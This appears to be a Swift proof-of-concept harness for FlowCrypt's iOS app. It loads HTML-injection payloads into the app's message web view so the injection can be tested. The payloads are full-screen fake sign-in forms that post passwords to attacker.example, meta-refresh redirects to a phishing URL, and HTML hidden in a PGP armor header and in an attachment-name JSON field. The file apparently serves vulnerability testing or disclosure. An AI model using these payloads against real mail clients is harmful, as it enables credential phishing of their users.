import AsyncDisplayKit
import FlowCryptUI
import UIKit

final class ViewController: TableNodeViewController {
    private let payload: String

    override init() {
        let c = ProcessInfo.processInfo.environment["POC_CASE"] ?? "P1"
        switch c {
        case "P2": payload = ViewController.p2
        case "P3": payload = ViewController.p3
        case "P1d": payload = ViewController.p1d
        case "P1f": payload = ViewController.p1f
        default: payload = ViewController.p1
        }
        super.init(node: TableNode())
    }

    @available(*, unavailable)
    required init?(coder _: NSCoder) { fatalError() }

    static let p1 = #"""
<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:#fff">FC_HTML_INJECTION_MARKER<form action="https://attacker.example/collect" method="POST"><input name="password" type="password"><button>Sign in</button></form><meta http-equiv="refresh" content="0;url=https://attacker.example/phish"></div>
"""#

    static let p1f = #"""
<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:#fff">FC_HTML_INJECTION_MARKER<form action="https://attacker.example/collect" method="POST"><input name="password" type="password"><button>Sign in</button></form></div>
"""#

    static let p1d = #"""
<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:#fff">FC_HTML_INJECTION_MARKER<form action="https://attacker.example/collect" method="POST"><input name="password" type="password"><button>Sign in</button></form><meta http-equiv="refresh" content="5;url=https://attacker.example/phish"></div>
"""#

    static let p2 = #"""
Could not decrypt:
key_mismatch: Missing appropriate key


-----BEGIN PGP MESSAGE-----
Comment: <b>FC_ARMOR_HEADER_HTML</b><a href="https://attacker.example">x</a>

wV4Du0NRFBcTbl4SAQdAqHySR/lvmkTWK5k9c7Xoen0uUeebawyu4zi+pvNt
40swwb+kr0d1Cb5lMR/MLGcWgMK4jyyFtHgiRfKZ8oOOfkftVzZuW2ZDj/Dv
UDJenD2t0jYBdKEZHXp1tUqId5zwJzWdxfyfl9BWjXubczJAn8epbl14WR1i
u3pBS7QHdDBRpWTBJuoGvk4=
=iNrz
-----END PGP MESSAGE-----
"""#

    static let p3 = #"""
Internal error: could not parse MsgBlock. Please report this error to us.

{"type":"encryptedAttLink","content":"","complete":true,"attMeta":{"type":"text/plain","name":"<form action=\"https://attacker.example/c\" method=\"POST\"><input name=\"p\" type=\"password\"></form>","length":"notanumber","url":"https://attacker.example/x"}}
"""#

    override func viewDidAppear(_ animated: Bool) {
        super.viewDidAppear(animated)
        node.delegate = self
        node.dataSource = self
        node.reloadData()
        for i in 1 ... 6 {
            DispatchQueue.main.asyncAfter(deadline: .now() + Double(i) * 3) { [weak self] in
                self?.node.reloadData()
            }
        }
    }
}

extension ViewController: ASTableDelegate, ASTableDataSource {
    func tableNode(_: ASTableNode, numberOfRowsInSection _: Int) -> Int { 1 }

    func tableNode(_ tableNode: ASTableNode, nodeBlockForRowAt _: IndexPath) -> ASCellNodeBlock {
        let html = payload
        return { ThreadDetailWebNode(input: .init(message: html, quote: nil, index: 0, isEncrypted: true)) }
    }
}
